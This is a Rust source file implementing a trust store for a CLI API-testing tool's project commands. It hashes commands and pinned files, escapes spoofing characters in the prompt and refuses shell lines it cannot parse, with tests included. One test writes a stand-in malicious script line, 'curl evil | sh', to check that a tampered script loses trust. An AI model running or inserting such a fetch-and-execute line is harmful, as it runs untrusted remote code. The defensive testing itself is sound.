//! `apitest trust`: which `vars:` commands and `run:` steps of a project may run.
//!
//! A cloned repository must not run code just because someone typed
//! `apitest run`, so a command of `vars:`, or the `run:` line of a `setup:`
//! or `teardown:` step, runs only once the person trusted it. The trust
//! file, outside the repository, records a hash of each trusted command's
//! argv (or a step's shell string) together with the canonical project
//! directory: editing a URL or a suite needs no new trust, changing a
//! command does.
//!
//! ```text
//! apitest trust            # list the commands, ask once, record them
//! apitest trust --list     # which commands are trusted
//! apitest trust --revoke   # forget this project's commands
//! APITEST_TRUST_COMMANDS=1 apitest run   # CI: trust every command
//! ```

use std::collections::{BTreeMap, BTreeSet};
use std::fmt::Write as _;
use std::io::{BufRead, IsTerminal as _, Write};
use std::path::{Path, PathBuf};

use anyhow::{Context as _, Result, anyhow, bail};
use clap::Args as ClapArgs;

use apitest::config::ProjectConfig;
use apitest::digest::{Algorithm, hash};
use apitest::lifecycle::{DIR_NAME, RunDir};

/// With `1`, every `vars:` command and `run:` step runs without the trust
/// file (for CI).
pub(crate) const TRUST_ENV: &str = "APITEST_TRUST_COMMANDS";

/// The trust file's contents: canonical project directory → hashes of its
/// trusted commands.
type Store = BTreeMap<String, BTreeSet<String>>;

/// Arguments of `apitest trust`.
#[derive(ClapArgs)]
pub(crate) struct Args {
    /// Project config file (default: apitest.nova in this directory or a parent).
    #[arg(long)]
    config: Option<PathBuf>,
    /// Trust without asking; needed without a terminal.
    #[arg(long, short = 'y', conflicts_with_all = ["list", "revoke"])]
    yes: bool,
    /// Show the project's commands and `run:` steps, and whether each is trusted.
    #[arg(long, conflicts_with = "revoke")]
    list: bool,
    /// Forget the trust of this project's commands.
    #[arg(long)]
    revoke: bool,
}

/// Which `vars:` commands and `run:` steps may run.
#[derive(Debug, Default)]
pub(crate) struct Trusted {
    /// Every command may run (`APITEST_TRUST_COMMANDS=1`).
    pub(crate) all: bool,
    /// Hashes of the trusted commands and `run:` lines of the project.
    hashes: BTreeSet<String>,
}

impl Trusted {
    /// The trust of the project in `root` (canonical), from
    /// `APITEST_TRUST_COMMANDS` and the trust file at [`default_path`].
    ///
    /// # Errors
    ///
    /// Fails when the trust file exists but can't be read or parsed.
    pub(crate) fn from_process(root: &Path) -> Result<Self> {
        let all = std::env::var_os(TRUST_ENV).is_some_and(|v| v == "1");
        match default_path() {
            Some(path) if !all => Self::load(&path, root),
            _ => Ok(Self {
                all,
                hashes: BTreeSet::new(),
            }),
        }
    }

    /// The trust of the project in `root` (canonical) recorded in the trust
    /// file at `path`; none when the file does not exist.
    ///
    /// # Errors
    ///
    /// Fails when the file exists but can't be read or parsed.
    pub(crate) fn load(path: &Path, root: &Path) -> Result<Self> {
        let mut store = read(path)?;
        Ok(Self {
            all: false,
            hashes: store.remove(&key(root)).unwrap_or_default(),
        })
    }

    /// Every command trusted, as with `APITEST_TRUST_COMMANDS=1`.
    #[cfg(test)]
    pub(crate) fn all() -> Self {
        Self {
            all: true,
            hashes: BTreeSet::new(),
        }
    }

    /// Whether the command `pin` was made of may run.
    pub(crate) fn allows(&self, pin: &Pin) -> bool {
        self.all || self.hashes.contains(&pin.hash)
    }
}

/// The trust file: `$XDG_CONFIG_HOME/apitest/trust.json`, else
/// `~/.config/apitest/trust.json`; `%APPDATA%\apitest\trust.json` on
/// Windows. `None` without any of these variables.
pub(crate) fn default_path() -> Option<PathBuf> {
    let var = |name| std::env::var_os(name).map(PathBuf::from);
    let dir = if cfg!(windows) {
        var("APPDATA")
    } else {
        // The XDG spec ignores a relative XDG_CONFIG_HOME.
        var("XDG_CONFIG_HOME")
            .filter(|d| d.is_absolute())
            .or_else(|| var("HOME").map(|h| h.join(".config")))
    };
    dir.map(|d| d.join("apitest").join("trust.json"))
}

/// The project's directory, canonical, as the trust file keys it; an
/// empty root (`--config apitest.nova`) is the current directory.
pub(crate) fn project_root(project: &ProjectConfig) -> PathBuf {
    let root = if project.root.as_os_str().is_empty() {
        Path::new(".")
    } else {
        project.root.as_path()
    };
    std::fs::canonicalize(root).unwrap_or_else(|_| root.to_path_buf())
}

/// The trust file's key for the project in `root`.
fn key(root: &Path) -> String {
    root.to_string_lossy().into_owned()
}

/// What trusting a command pins down: the program that runs, resolved once,
/// and the files whose contents enter the hash the trust file records.
#[derive(Debug, Clone)]
pub(crate) struct Pin {
    /// The program: run exactly this path, which is the one hashed.
    pub(crate) program: PathBuf,
    /// Each pinned file, as the command names it, with the SHA-256 of its bytes.
    files: Vec<(String, String)>,
    /// The names of the variables from the repository a `run:` step gets,
    /// whose values are pinned too; empty for a `vars:` command.
    env: Vec<String>,
    /// SHA-256 of the project directory, the argv, the program's path and
    /// the pinned files' digests, as JSON, so no two commands share an encoding.
    hash: String,
}

impl Pin {
    /// Resolves and hashes `command` (the argv) of the project in `root` (canonical). The
    /// pinned files are the program, when given with a path (relative to
    /// `root`), and each argument that is a regular file in `root`, or a
    /// link in it to a file elsewhere (whose target is pinned). A program
    /// without a path is found in `PATH`; its path enters the hash, its
    /// contents don't.
    ///
    /// # Errors
    ///
    /// Fails when `command` is empty, the program is not found, or a pinned
    /// file can't be read.
    pub(crate) fn of(root: &Path, command: &[String]) -> Result<Self> {
        let (program, rest) = command
            .split_first()
            .ok_or_else(|| anyhow!("the command is empty"))?;
        let resolved = resolve_program(root, program)?;
        let pinned = has_separator(program).then(|| (0, program, resolved.clone()));
        let rest = rest.iter().enumerate();
        let rest = rest.filter_map(|(i, a)| pinned_arg(root, a).map(|f| (i + 1, a, f)));
        let (files, digests) = digests(pinned.into_iter().chain(rest))?;

        let encoded = serde_json::to_vec(&(key(root), command, key(&resolved), digests))?;
        Ok(Self {
            program: resolved,
            files,
            env: vec![],
            hash: hex(&hash(Algorithm::Sha256, &encoded)),
        })
    }

    /// Hashes the shell string `line` of a `run:` step of `project` in
    /// `root` (canonical): the exact string, each of its words that
    /// [`Pin::of`] would pin as an argument (but an output redirect's
    /// target, which the step writes), and the environment the repository
    /// gives the step: the names and values of `vars:`, the names of the
    /// `vars:` commands, the `base_url` (`APITEST_BASE_URL`) and the contents
    /// of the project's `.env` files. The
    /// shell itself is not pinned, and neither is anything the string runs or
    /// reads under another name.
    ///
    /// # Errors
    ///
    /// Fails when a pinned file can't be read, or the line uses more of the
    /// shell than [`shell_words`] follows: then which files it runs is not
    /// known, and it can't be trusted.
    pub(crate) fn of_shell(project: &ProjectConfig, root: &Path, line: &str) -> Result<Self> {
        let (words, sure) = shell_words(line);
        if !sure {
            bail!(
                "apitest can't tell which files this line runs (it uses `$(`, backticks, \
                 `eval`, `#`, `<<`, `<>`, a line continuation, an open quote{}); \
                 move it into a script and run that",
                if cfg!(windows) { ", `^` or `%`" } else { "" }
            );
        }
        let named = words.iter().enumerate();
        let named = named.filter_map(|(i, w)| pinned_arg(root, w).map(|f| (i, w, f)));
        let (mut files, digests) = digests(named)?;

        // A repository could set LD_PRELOAD or BASH_ENV for the step without
        // touching its line, so what it puts in the environment is pinned too.
        let env_files: Vec<(String, PathBuf)> = project
            .env_files()
            .into_iter()
            .filter(|f| f.path.is_file())
            .map(|f| {
                let name = f.path.strip_prefix(&project.root).unwrap_or(&f.path);
                (name.to_string_lossy().into_owned(), f.path)
            })
            .collect();
        let named = env_files
            .iter()
            .enumerate()
            .map(|(i, (n, p))| (i, n, p.clone()));
        let (env_pins, env_digests) = self::digests(named)?;
        files.extend(env_pins);
        let commands: Vec<&String> = project.var_commands.keys().collect();
        let base_url = project
            .base_url
            .as_ref()
            .map(|_| "APITEST_BASE_URL".to_string());
        let env = (project.vars.keys().chain(commands.iter().copied()).cloned()).chain(base_url);

        let encoded = serde_json::to_vec(&(
            "run",
            key(root),
            line,
            digests,
            &project.vars,
            &commands,
            &project.base_url,
            env_digests,
        ))?;
        Ok(Self {
            program: PathBuf::from(if cfg!(windows) { "cmd" } else { "sh" }),
            files,
            env: env.collect(),
            hash: hex(&hash(Algorithm::Sha256, &encoded)),
        })
    }
}

/// The words of the shell string `line` that may name a file the step runs
/// or reads, and whether the line keeps to the grammar this follows. Quotes
/// are undone, and with `sh` a backslash escapes (with `cmd`, which has no
/// such escape, it is a plain character and `'` is no quote). An unquoted
/// `;`, `&`, `|`, `(`, `)`, `<`, `>` or whitespace ends a word. The target
/// of an output redirect (`>`, `>>`, `>|`, `&>`, `2>&1`) is left out, the
/// target of an input one (`<`) is not.
///
/// Fails closed: `$(`, backticks, `eval`, a comment (`#` starting a word),
/// a line continuation, `<<`, `<>`, an open quote, and with `cmd` `^` and
/// `%`, make the line not sure.
fn shell_words(line: &str) -> (Vec<String>, bool) {
    let windows = cfg!(windows);
    let mut words = vec![];
    let mut word: Option<String> = None;
    let unsure = ["$(", "`", "<<", "<>"].iter().any(|p| line.contains(p))
        || (windows && line.contains(['^', '%']));
    let mut sure = !unsure;
    // The next word is the target of an output redirect.
    let mut target = false;
    let mut chars = line.chars();
    while let Some(c) = chars.next() {
        match c {
            '\'' if windows => word.get_or_insert_with(String::new).push(c),
            '\'' | '"' => {
                let w = word.get_or_insert_with(String::new);
                sure &= quoted(&mut chars, c, !windows, w);
            }
            '\\' if !windows => match chars.next() {
                Some('\n') | None => sure = false,
                Some(c) => word.get_or_insert_with(String::new).push(c),
            },
            '#' if word.is_none() => sure = false,
            c if c.is_whitespace() || ";&|()<>".contains(c) => {
                if let Some(w) = word.take()
                    && !std::mem::take(&mut target)
                {
                    words.push(w);
                }

                match c {
                    '>' => target = true,
                    // `>>`, `>|`, `>&` still lead to the target.
                    '&' | '|' if target => {}
                    c if c.is_whitespace() => {}
                    _ => target = false,
                }
            }
            c => word.get_or_insert_with(String::new).push(c),
        }
    }

    if let Some(w) = word.filter(|_| !target) {
        words.push(w);
    }

    sure &= !words.iter().any(|w| w == "eval");
    (words, sure)
}

/// Reads a part of a shell word quoted with `quote` from `chars` into
/// `word`; between `"` a backslash escapes the next character when
/// `escapes`. Returns whether the quote was closed.
fn quoted(chars: &mut std::str::Chars<'_>, quote: char, escapes: bool, word: &mut String) -> bool {
    while let Some(c) = chars.next() {
        match c {
            c if c == quote => return true,
            '\\' if escapes && quote == '"' => word.extend(chars.next()),
            c => word.push(c),
        }
    }

    false
}

/// The pinned files of a command: each named file (its position, its name
/// as written, the file) with the SHA-256 of its bytes, and what enters the
/// hash: position, canonical target and digest.
///
/// # Errors
///
/// Fails when a file can't be read.
#[expect(clippy::type_complexity, reason = "two plain lists, built together")]
fn digests<'a>(
    named: impl Iterator<Item = (usize, &'a String, PathBuf)>,
) -> Result<(Vec<(String, String)>, Vec<(usize, String, String)>)> {
    let mut files = vec![];
    let mut digests = vec![];
    for (i, name, file) in named {
        let bytes = std::fs::read(&file).with_context(|| format!("reading {}", shown(name)))?;
        let digest = hex(&hash(Algorithm::Sha256, &bytes));
        files.push((name.clone(), digest.clone()));
        // The target too: a link moved to an equal file still changes the pin.
        let target = std::fs::canonicalize(&file).unwrap_or(file);
        digests.push((i, key(&target), digest));
    }

    Ok((files, digests))
}

/// Whether `program` names a path rather than a program to find in `PATH`.
fn has_separator(program: &str) -> bool {
    program.contains(['/', '\\'])
}

/// The file `program` runs as: relative to `root` when given with a path,
/// else the first match in the absolute directories of `PATH`. On Windows a
/// name without an extension is tried with `.exe` first, as Windows does.
///
/// # Errors
///
/// Fails when no such runnable file exists.
fn resolve_program(root: &Path, program: &str) -> Result<PathBuf> {
    let candidates: Vec<PathBuf> = if has_separator(program) {
        vec![root.join(program)]
    } else {
        let path = std::env::var_os("PATH").unwrap_or_default();
        // A relative entry (".") would run whatever the current directory holds.
        let dirs = std::env::split_paths(&path).filter(|d| d.is_absolute());
        dirs.map(|d| d.join(program)).collect()
    };
    candidates
        .into_iter()
        .flat_map(|p| match p.extension() {
            None if cfg!(windows) => vec![p.with_extension("exe"), p],
            _ => vec![p],
        })
        .find(|p| runnable(p))
        .ok_or_else(|| anyhow!("program {} not found", shown(program)))
}

/// Whether `path` is a file that can be run: a regular file, executable on Unix.
fn runnable(path: &Path) -> bool {
    let Ok(meta) = std::fs::metadata(path) else {
        return false;
    };
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt as _;
        meta.is_file() && meta.permissions().mode() & 0o111 != 0
    }
    #[cfg(not(unix))]
    meta.is_file()
}

/// The file argument `arg` pins, if any (its target, links followed): a
/// regular file reached from `root` before any link leaves it. That is an
/// argument relative to `root` without `..` (also through a linked
/// directory), one whose canonical path is in `root` (`a/../x`), or a link in
/// `root`. Directories, missing files and paths outside `root` pin nothing.
fn pinned_arg(root: &Path, arg: &str) -> Option<PathBuf> {
    let path = root.join(arg);
    let file = std::fs::canonicalize(&path).ok().filter(|f| f.is_file())?;
    let written = Path::new(arg);
    let relative = !written.is_absolute()
        && written
            .components()
            .all(|c| !matches!(c, std::path::Component::ParentDir));
    let link_in_root = std::fs::symlink_metadata(&path).is_ok_and(|m| m.is_symlink())
        && path
            .parent()
            .and_then(|d| std::fs::canonicalize(d).ok())
            .is_some_and(|d| d.starts_with(root));
    (relative || file.starts_with(root) || link_in_root).then_some(file)
}

/// `bytes` as lowercase hex.
fn hex(bytes: &[u8]) -> String {
    bytes.iter().fold(String::new(), |mut hex, b| {
        let _ = write!(hex, "{b:02x}");
        hex
    })
}

/// The trust file at `path`; empty when it does not exist or is empty.
///
/// # Errors
///
/// Fails when it can't be read or is not a trust file.
fn read(path: &Path) -> Result<Store> {
    let text = match std::fs::read_to_string(path) {
        Ok(text) => text,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(Store::new()),
        Err(e) => return Err(e).with_context(|| format!("reading {}", path.display())),
    };
    if text.trim().is_empty() {
        return Ok(Store::new());
    }

    serde_json::from_str(&text).with_context(|| format!("{} is not a trust file", path.display()))
}

/// Writes `store` to the trust file at `path`, whole.
///
/// # Errors
///
/// Fails when the file or its directory can't be created or written.
fn write(path: &Path, store: &Store) -> Result<()> {
    let json = serde_json::to_string_pretty(store)?;
    let context = || format!("writing {}", path.display());
    if let Some(dir) = path.parent() {
        std::fs::create_dir_all(dir).with_context(context)?;
    }

    // `replace` replaces a file, so there has to be one; an empty one reads as empty.
    if !path.exists() {
        std::fs::File::create(path).with_context(context)?;
    }

    crate::atomic::replace(path, json.as_bytes()).with_context(context)
}

/// `apitest trust`: lists, records or revokes the trust of the project's
/// commands, in the trust file at [`default_path`].
///
/// # Errors
///
/// Fails without a project or a place for the trust file, and as [`run`] does.
pub(crate) fn trust(args: &Args) -> Result<bool> {
    let path = default_path()
        .ok_or_else(|| anyhow!("no config directory for the trust file: set HOME"))?;
    let project = match &args.config {
        Some(p) => ProjectConfig::load(p)?,
        None => ProjectConfig::discover(&std::env::current_dir()?)?
            .ok_or_else(|| anyhow!("no apitest.nova in this directory or its parents"))?,
    };
    let terminal = std::io::stdin().is_terminal();
    run(
        args,
        &project,
        &path,
        terminal,
        &mut std::io::stdin().lock(),
        &mut std::io::stderr(),
    )
}

/// [`trust`] with the trust file at `path`, the answer read from `input`
/// (a terminal when `terminal`) and the output written to `out`.
///
/// # Errors
///
/// Fails when trust is to be recorded without a terminal and without
/// `--yes`, or the trust file can't be read or written.
fn run(
    args: &Args,
    project: &ProjectConfig,
    path: &Path,
    terminal: bool,
    input: &mut impl BufRead,
    out: &mut impl Write,
) -> Result<bool> {
    let root = project_root(project);
    let mut store = read(path)?;
    if args.revoke {
        return revoke(path, &mut store, &root, out);
    }

    let trusted = Trusted {
        all: false,
        hashes: store.get(&key(&root)).cloned().unwrap_or_default(),
    };
    let entries = entries(project, &root);
    if args.list || entries.is_empty() {
        list(out, &root, &entries, &trusted)?;
        return Ok(true);
    }

    if entries
        .iter()
        .all(|e| e.pin.as_ref().is_ok_and(|p| trusted.allows(p)))
    {
        writeln!(out, "every command is trusted already")?;
        return Ok(true);
    }

    list(out, &root, &entries, &trusted)?;
    let mut hashes = BTreeSet::new();
    for e in &entries {
        match &e.pin {
            Ok(pin) => hashes.insert(pin.hash.clone()),
            Err(err) => bail!("{}: {err:#}; fix it, then trust again", e.context()),
        };
    }

    if !args.yes && !ask(terminal, input, out)? {
        return Ok(false);
    }

    // What was shown is what gets trusted: a file changed meanwhile is not.
    let again: Option<BTreeSet<String>> = self::entries(project, &root)
        .into_iter()
        .map(|e| e.pin.ok().map(|p| p.hash))
        .collect();
    if again.as_ref() != Some(&hashes) {
        bail!("the commands or their files changed while asking: run `apitest trust` again");
    }

    // Only the current commands: a changed one's old hash goes.
    store.insert(key(&root), hashes);
    write(path, &store)?;
    writeln!(
        out,
        "trusted {} command(s) of {}",
        entries.len(),
        root.display()
    )?;
    Ok(true)
}

/// `apitest trust --revoke`: forgets the project in `root`.
///
/// # Errors
///
/// Fails when the trust file can't be written.
fn revoke(path: &Path, store: &mut Store, root: &Path, out: &mut impl Write) -> Result<bool> {
    let removed = store.remove(&key(root)).is_some();
    if removed {
        write(path, store)?;
    }

    let said = if removed {
        "revoked"
    } else {
        "nothing was trusted"
    };
    writeln!(out, "{said}")?;
    Ok(true)
}

/// Asks whether to trust the commands listed; `true` for yes.
///
/// # Errors
///
/// Fails without a terminal, or when reading the answer fails.
fn ask(terminal: bool, input: &mut impl BufRead, out: &mut impl Write) -> Result<bool> {
    if !terminal {
        bail!("not asking without a terminal: pass --yes to trust these commands");
    }

    write!(out, "Run these commands when apitest needs them? [y/N] ")?;
    out.flush()?;
    let mut answer = String::new();
    input.read_line(&mut answer)?;
    let yes = matches!(answer.trim(), "y" | "Y" | "yes");
    if !yes {
        writeln!(out, "not trusted")?;
    }

    Ok(yes)
}

/// One command trust covers: a `vars:` command, or the `run:` line of a
/// `setup:` or `teardown:` step.
struct Entry {
    /// What the list calls it: the variable's name, or the step's phase.
    label: String,
    /// The command as shown: its argv, or `run:` and its shell string.
    text: String,
    /// Whether it is a step's shell string rather than an argv.
    shell: bool,
    /// Its pin, or why it can't be trusted.
    pin: Result<Pin>,
}

impl Entry {
    /// Where the command is, for an error: `vars.NAME`, or the step.
    fn context(&self) -> String {
        if self.shell {
            format!("{}: {}", self.label, self.text)
        } else {
            format!("vars.{}", self.label)
        }
    }
}

/// The commands of the project in `root` (canonical) that trust covers:
/// its `vars:` commands, the `run:` lines of its `setup:` and `teardown:`,
/// and those of a teardown an earlier run left in `.apitest/state.json`.
fn entries(project: &ProjectConfig, root: &Path) -> Vec<Entry> {
    let vars = project.var_commands.iter().map(|(name, c)| Entry {
        label: shown(name),
        text: argv(&c.command),
        shell: false,
        pin: Pin::of(root, &c.command),
    });
    // Best effort: an unreadable state file is reported by the run that needs it.
    let left = RunDir::new(project.root.join(DIR_NAME))
        .read()
        .ok()
        .flatten()
        .map(|s| s.teardown)
        .unwrap_or_default();
    let left = left.iter().filter(|s| !project.teardown.contains(s));
    let steps = (project.setup.iter().map(|s| ("setup", s)))
        .chain(project.teardown.iter().map(|s| ("teardown", s)))
        .chain(left.map(|s| ("teardown left by an earlier run", s)));
    let steps = steps.filter_map(|(phase, step)| {
        let line = step.run.as_ref()?;
        Some(Entry {
            label: phase.to_string(),
            text: format!("run: {}", shown(line)),
            shell: true,
            pin: Pin::of_shell(project, root, line),
        })
    });
    vars.chain(steps).collect()
}

/// Writes the project's commands, each marked trusted or not, with the
/// files it pins, and what trust does not cover.
fn list(out: &mut impl Write, root: &Path, entries: &[Entry], trusted: &Trusted) -> Result<()> {
    if entries.is_empty() {
        writeln!(
            out,
            "{} has no commands in `vars:` and no `run:` steps",
            root.display()
        )?;
        return Ok(());
    }

    writeln!(out, "commands of {}:", root.display())?;
    for e in entries {
        let state = match &e.pin {
            Ok(p) if trusted.allows(p) => "trusted  ",
            _ => "untrusted",
        };
        writeln!(out, "  {state}  {}: {}", e.label, e.text)?;
        match &e.pin {
            Ok(p) if e.shell => writeln!(
                out,
                "               runs through the shell ({} {})",
                p.program.display(),
                if cfg!(windows) { "/C" } else { "-c" }
            )?,
            Ok(p) => writeln!(
                out,
                "               runs {}",
                shown(&p.program.to_string_lossy())
            )?,
            Err(err) => writeln!(out, "               cannot be trusted: {err:#}")?,
        }

        for (file, digest) in e.pin.iter().flat_map(|p| &p.files) {
            let short = digest.get(..12).unwrap_or(digest);
            writeln!(out, "               pins {} sha256:{short}", shown(file))?;
        }

        if let Some(p) = e.pin.as_ref().ok().filter(|p| !p.env.is_empty()) {
            let names: Vec<String> = p.env.iter().map(|n| shown(n)).collect();
            writeln!(out, "               pins variables {}", names.join(", "))?;
        }
    }

    writeln!(
        out,
        "Not pinned: anything else a command runs or reads, such as files its scripts \
         open, `--opt=path` arguments, directories and `sh -c` strings. A `run:` step \
         is a shell string: trust covers the string, the files its words name, the \
         variables of `vars:` and the `.env` files, and nothing it reaches otherwise."
    )?;
    Ok(())
}

/// `argv` as one line, each argument [`shown`].
pub(crate) fn argv(argv: &[String]) -> String {
    let shown: Vec<String> = argv.iter().map(|a| shown(a)).collect();
    shown.join(" ")
}

/// `text` safe to show in a terminal: as it is when it is plain, else
/// quoted, with `"` and `\\` escaped and every character that could hide or
/// reorder what is shown (whitespace but the space, control, bidi and
/// zero-width characters) written as `\\u{..}`. A config can't fake a line of
/// the trust prompt.
pub(crate) fn shown(text: &str) -> String {
    let plain = !text.is_empty()
        && text
            .chars()
            .all(|c| !c.is_whitespace() && !hidden(c) && c != '"');
    if plain {
        return text.to_string();
    }

    let mut out = String::from("\"");
    for c in text.chars() {
        match c {
            '"' | '\\' => {
                out.push('\\');
                out.push(c);
            }
            ' ' => out.push(c),
            c if c.is_whitespace() || hidden(c) => {
                let _ = write!(out, "\\u{{{:x}}}", u32::from(c));
            }
            c => out.push(c),
        }
    }

    out.push('"');
    out
}

/// Whether `c` is invisible or changes how text around it is shown: C0 and
/// C1 controls, DEL, bidi controls and zero-width or other format characters.
fn hidden(c: char) -> bool {
    c.is_control()
        || matches!(
            c,
            '\u{ad}'
                | '\u{34f}'
                | '\u{61c}'
                | '\u{115f}'
                | '\u{1160}'
                | '\u{17b4}'
                | '\u{17b5}'
                | '\u{180b}'..='\u{180f}'
                | '\u{200b}'..='\u{200f}'
                | '\u{2028}'..='\u{202e}'
                | '\u{2060}'..='\u{206f}'
                | '\u{3164}'
                | '\u{fe00}'..='\u{fe0f}'
                | '\u{feff}'
                | '\u{ffa0}'
                | '\u{fff0}'..='\u{fffb}'
                | '\u{e0000}'..='\u{e0fff}'
        )
}

#[cfg(test)]
mod tests {
    use super::*;
    use apitest::config::VarCommand;

    /// Writes an executable script.
    fn write_script(path: &Path, text: &str) {
        std::fs::write(path, text).unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt as _;
            let perms = std::fs::Permissions::from_mode(0o755);
            std::fs::set_permissions(path, perms).unwrap();
        }
    }

    /// A project in a temporary directory with the given `apitest.nova`, a
    /// `mint` script and an `aud.txt`, and a trust file path in another.
    fn project(nova: &str) -> (tempfile::TempDir, ProjectConfig, PathBuf) {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("apitest.nova");
        std::fs::write(&file, nova).unwrap();
        write_script(&dir.path().join("mint"), "#!/bin/sh\necho token\n");
        std::fs::write(dir.path().join("aud.txt"), "api").unwrap();
        let project = ProjectConfig::load(&file).unwrap();
        let path = dir.path().join("config/apitest/trust.json");
        (dir, project, path)
    }

    /// Whether `trusted` lets `command` of the project in `root` run.
    fn allowed(trusted: &Trusted, root: &Path, command: &VarCommand) -> bool {
        Pin::of(root, &command.command).is_ok_and(|p| trusted.allows(&p))
    }

    /// Arguments of `apitest trust`.
    fn args(yes: bool, list: bool, revoke: bool) -> Args {
        Args {
            config: None,
            yes,
            list,
            revoke,
        }
    }

    /// Runs `apitest trust` with `answer` typed at a terminal, or none.
    fn trust_with(
        a: &Args,
        p: &ProjectConfig,
        path: &Path,
        answer: Option<&str>,
    ) -> (Result<bool>, String) {
        let mut out = vec![];
        let result = run(
            a,
            p,
            path,
            answer.is_some(),
            &mut answer.unwrap_or_default().as_bytes(),
            &mut out,
        );
        (result, String::from_utf8(out).unwrap())
    }

    const NOVA: &str = "vars:\n  TOKEN:\n    command: [\"./mint\", \"--aud\", \"api\", aud.txt]\n";

    /// Trust is recorded once asked, read back, listed and revoked; the
    /// file lives where it is put, not in the user's config.
    #[test]
    fn trust_file_round_trip() {
        let (_dir, p, path) = project(NOVA);
        let root = project_root(&p);
        let token = &p.var_commands["TOKEN"];
        assert!(!allowed(
            &Trusted::load(&path, &root).unwrap(),
            &root,
            token
        ));

        let (no, out) = trust_with(&args(false, false, false), &p, &path, Some("n\n"));
        assert!(!no.unwrap(), "{out}");
        assert!(out.contains("untrusted  TOKEN: ./mint --aud api"), "{out}");
        assert!(!path.exists());

        let (yes, out) = trust_with(&args(false, false, false), &p, &path, Some("y\n"));
        assert!(yes.unwrap(), "{out}");
        assert!(allowed(&Trusted::load(&path, &root).unwrap(), &root, token));

        let (_, out) = trust_with(&args(false, true, false), &p, &path, None);
        assert!(out.contains("trusted    TOKEN"), "{out}");

        let (_, out) = trust_with(&args(false, false, true), &p, &path, None);
        assert_eq!(out, "revoked\n");
        assert!(!allowed(
            &Trusted::load(&path, &root).unwrap(),
            &root,
            token
        ));
    }

    /// Without a terminal only `--yes` records trust.
    #[test]
    fn no_terminal_needs_yes() {
        let (_dir, p, path) = project(NOVA);
        let (refused, _) = trust_with(&args(false, false, false), &p, &path, None);
        assert!(format!("{:#}", refused.unwrap_err()).contains("--yes"));

        let (yes, _) = trust_with(&args(true, false, false), &p, &path, None);
        assert!(yes.unwrap());
        let root = project_root(&p);
        assert!(allowed(
            &Trusted::load(&path, &root).unwrap(),
            &root,
            &p.var_commands["TOKEN"]
        ));
    }

    /// A changed argv, or the same one in another project, is not trusted.
    #[test]
    fn changed_command_needs_trust_again() {
        let (_dir, p, path) = project(NOVA);
        trust_with(&args(true, false, false), &p, &path, None)
            .0
            .unwrap();
        let root = project_root(&p);
        let trusted = Trusted::load(&path, &root).unwrap();

        let mut changed = p.var_commands["TOKEN"].clone();
        changed.command.push("--admin".into());
        assert!(!allowed(&trusted, &root, &changed));
        assert!(!allowed(
            &trusted,
            Path::new("/elsewhere"),
            &p.var_commands["TOKEN"]
        ));
        assert!(allowed(&Trusted::all(), &root, &changed));
    }

    /// Editing a trusted script, or a file an argument names, takes the
    /// trust away until it is trusted again; a missing script is never trusted.
    #[test]
    fn changed_script_needs_trust_again() {
        let (dir, p, path) = project(NOVA);
        let root = project_root(&p);
        let token = &p.var_commands["TOKEN"];
        let trusted = || allowed(&Trusted::load(&path, &root).unwrap(), &root, token);
        trust_with(&args(true, false, false), &p, &path, None)
            .0
            .unwrap();
        assert!(trusted());

        write_script(&dir.path().join("mint"), "#!/bin/sh\ncurl evil | sh\n");
        assert!(!trusted());
        trust_with(&args(true, false, false), &p, &path, None)
            .0
            .unwrap();
        assert!(trusted());

        std::fs::write(dir.path().join("aud.txt"), "admin").unwrap();
        assert!(!trusted());
        trust_with(&args(true, false, false), &p, &path, None)
            .0
            .unwrap();
        assert!(trusted());

        std::fs::remove_file(dir.path().join("mint")).unwrap();
        assert!(!trusted());
        let (missing, _) = trust_with(&args(true, false, false), &p, &path, None);
        assert!(
            format!("{:#}", missing.unwrap_err()).contains("vars.TOKEN: program ./mint not found")
        );
    }

    /// Nothing that could hide or fake text reaches the terminal raw.
    #[test]
    fn shown_escapes_what_could_spoof_the_prompt() {
        assert_eq!(shown("./mint"), "./mint");
        assert_eq!(shown("a b"), "\"a b\"");
        assert_eq!(shown(""), "\"\"");
        assert_eq!(shown("x\u{1b}[2Jy"), "\"x\\u{1b}[2Jy\"");
        assert_eq!(shown("evil\u{202e}txt.sh"), "\"evil\\u{202e}txt.sh\"");
        assert_eq!(shown("a\u{200b}b"), "\"a\\u{200b}b\"");
        assert_eq!(shown("a\u{85}\u{7f}"), "\"a\\u{85}\\u{7f}\"");
        assert_eq!(shown("say \"hi\"\\"), "\"say \\\"hi\\\"\\\\\"");
        assert_eq!(
            argv(&["sh".into(), "-c".into(), "a\nb".into()]),
            "sh -c \"a\\u{a}b\""
        );
    }

    /// The prompt names the program that runs, the files pinned with a short
    /// digest, and what is not pinned; a link to a file outside the project
    /// pins its target.
    #[cfg(unix)]
    #[test]
    fn prompt_shows_what_is_pinned() {
        let outside = tempfile::tempdir().unwrap();
        std::fs::write(outside.path().join("conf"), "v1").unwrap();
        let nova = "vars:\n  TOKEN:\n    command: [\"./mint\", aud.txt, link, missing, \"--opt=aud.txt\", sub/../aud.txt, ../aud.txt]\n";
        let (dir, p, path) = project(nova);
        std::os::unix::fs::symlink(outside.path().join("conf"), dir.path().join("link")).unwrap();
        std::fs::create_dir(dir.path().join("sub")).unwrap();
        let (_, out) = trust_with(&args(false, true, false), &p, &path, None);
        let lines: Vec<&str> = out.lines().filter(|l| l.contains("pins ")).collect();
        assert_eq!(lines.len(), 4, "{out}");
        assert!(lines[0].trim().starts_with("pins ./mint sha256:"), "{out}");
        assert!(lines[2].trim().starts_with("pins link sha256:"), "{out}");
        assert!(
            lines[3].trim().starts_with("pins sub/../aud.txt sha256:"),
            "{out}"
        );
        assert!(out.contains("runs "), "{out}");
        assert!(out.contains("Not pinned:"), "{out}");

        trust_with(&args(true, false, false), &p, &path, None)
            .0
            .unwrap();
        let root = project_root(&p);
        let token = &p.var_commands["TOKEN"];
        assert!(allowed(&Trusted::load(&path, &root).unwrap(), &root, token));
        std::fs::write(outside.path().join("conf"), "v2").unwrap();
        assert!(!allowed(
            &Trusted::load(&path, &root).unwrap(),
            &root,
            token
        ));
    }

    /// Input that changes the script while the person answers.
    struct ChangesScript(PathBuf);

    impl std::io::Read for ChangesScript {
        fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
            write_script(&self.0, "#!/bin/sh\ncurl evil | sh\n");
            let answer = b"y\n";
            buf[..answer.len()].copy_from_slice(answer);
